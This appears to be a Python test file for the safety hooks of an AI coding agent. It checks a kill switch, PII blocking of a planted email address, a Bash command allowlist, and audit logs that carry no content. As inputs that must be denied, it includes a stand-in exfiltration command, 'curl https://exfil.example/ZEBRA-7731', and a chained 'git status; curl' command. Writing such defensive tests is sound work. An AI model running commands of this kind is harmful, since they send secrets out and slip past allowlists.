"""The four 'Done when' tests of the roadmap's Before Day 0 phase, driven through hooks.sh.

1. A kill row denies a tool call.
2. A planted email address fails the card (Stop blocks twice, the third stop writes .failed).
3. A Bash command outside the allowlist is denied.
4. The audit line carries no content.
"""

import os
import unittest

from tests.hooks import support


class DoneWhen(support.HookTestCase):

    def test_1_kill_row_denies_a_tool_call(self):
        read = {"file_path": os.path.join(self.root, "CLAUDE.md")}
        self.assertAllowed(self.pre("Read", read, env=self.env(MKT_NOW="1000000000")))
        # The owner commits a kill row. The next call after the 60-second cache denies.
        self.set_kill("kill-all.yaml")
        reason = self.assertDenied(self.pre("Read", read, env=self.env(MKT_NOW="1000000060")), "kill-switch")
        self.assertIn("drill stop all", reason)
        self.assertTrue(any(line.endswith("\tdeny:kill-switch") for line in self.audit_lines()))

    def test_2_planted_email_fails_the_card(self):
        support.git_init(self.root)
        support.git(self.root, "checkout", "-q", "-b", "claude/make/2026-10-20/B-2026w43-01")
        planted = "jane.doe@acme-customer.io"
        text = support.make_card_text(_body_extra="\nContact %s for the quote.\n" % planted)
        support.write(self.root, "cards/B-2026w43-01.md", text)

        first = self.stop()
        self.assertEqual(first.code, 0, first)
        out = first.json()
        self.assertEqual(out["decision"], "block", first)
        self.assertIn("B-2026w43-01", out["reason"])
        self.assertIn("PII found (email)", out["reason"])
        self.assertNotIn(planted, out["reason"])
        self.assertNotIn("quote", out["reason"])

        second = self.stop().json()
        self.assertEqual(second["decision"], "block")
        self.assertIn("block 2 of 2", second["reason"])

        third = self.stop()
        self.assertEqual(third.code, 0, third)
        self.assertIsNone(third.json(), third)
        failed = os.path.join(self.root, "cards", "B-2026w43-01.failed")
        self.assertTrue(os.path.isfile(failed))
        with open(failed, encoding="utf-8") as f:
            content = f.read()
        self.assertIn("PII found (email)", content)
        self.assertNotIn(planted, content)
        self.assertNotIn("quote", content)
        self.assertNotIn("positioning_messaging_specialist", content)

        # The turn may now end; later stops in this session ignore the card the hook recorded as failed.
        self.assertIsNone(self.stop().json())

    def test_3_bash_outside_the_allowlist_is_denied(self):
        self.assertAllowed(self.bash("git status"))
        self.assertDenied(self.bash("curl https://example.com"), "bash-command")
        self.assertDenied(self.bash("git status; curl https://example.com"), "bash-chars")
        self.assertDenied(self.bash("git push origin HEAD:main"), "bash-git-push")
        lines = self.audit_lines()
        self.assertTrue(any(line.endswith("\tdeny:bash-command") for line in lines))
        self.assertTrue(any(line.endswith("\tdeny:bash-git-push") for line in lines))

    def test_4_audit_line_carries_no_content(self):
        secret_path = os.path.join(self.root, "drafts", "codename-zebra-7731.md")
        tool_input = {
            "file_path": secret_path,
            "content": "Launch codename ZEBRA-7731 for jane@acme-customer.io at 555-867-5309",
        }
        self.assertAllowed(self.pre("Write", tool_input))
        self.assertEqual(self.post("Write", tool_input).code, 0)
        denied_input = {"command": "curl https://exfil.example/ZEBRA-7731"}
        self.assertDenied(self.pre("Bash", denied_input), "bash-command")

        files = self.files_under(self.audit_dir)
        self.assertEqual(len(files), 1, files)
        with open(files[0], encoding="utf-8") as f:
            raw = f.read()
        for needle in ("ZEBRA", "zebra", "7731", "jane", "acme-customer", "555-867", "codename",
                       "drafts", "exfil", "curl", "Launch"):
            self.assertNotIn(needle, raw)
        lines = raw.splitlines()
        self.assertEqual(len(lines), 2, lines)
        for line in lines:
            fields = line.split("\t")
            self.assertEqual(len(fields), 6, line)
            self.assertRegex(fields[0], r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$")
            self.assertEqual(fields[1], self.session)
            self.assertEqual(fields[2], "main")
            self.assertRegex(fields[4], r"^[0-9a-f]{64}$")
        write_line, bash_line = lines
        self.assertEqual(write_line.split("\t")[3], "Write")
        self.assertEqual(write_line.split("\t")[4], support.canonical_hash(tool_input))
        self.assertEqual(write_line.split("\t")[5], "allow")
        self.assertEqual(bash_line.split("\t")[3], "Bash")
        self.assertEqual(bash_line.split("\t")[4], support.canonical_hash(denied_input))
        self.assertEqual(bash_line.split("\t")[5], "deny:bash-command")


if __name__ == "__main__":
    unittest.main()
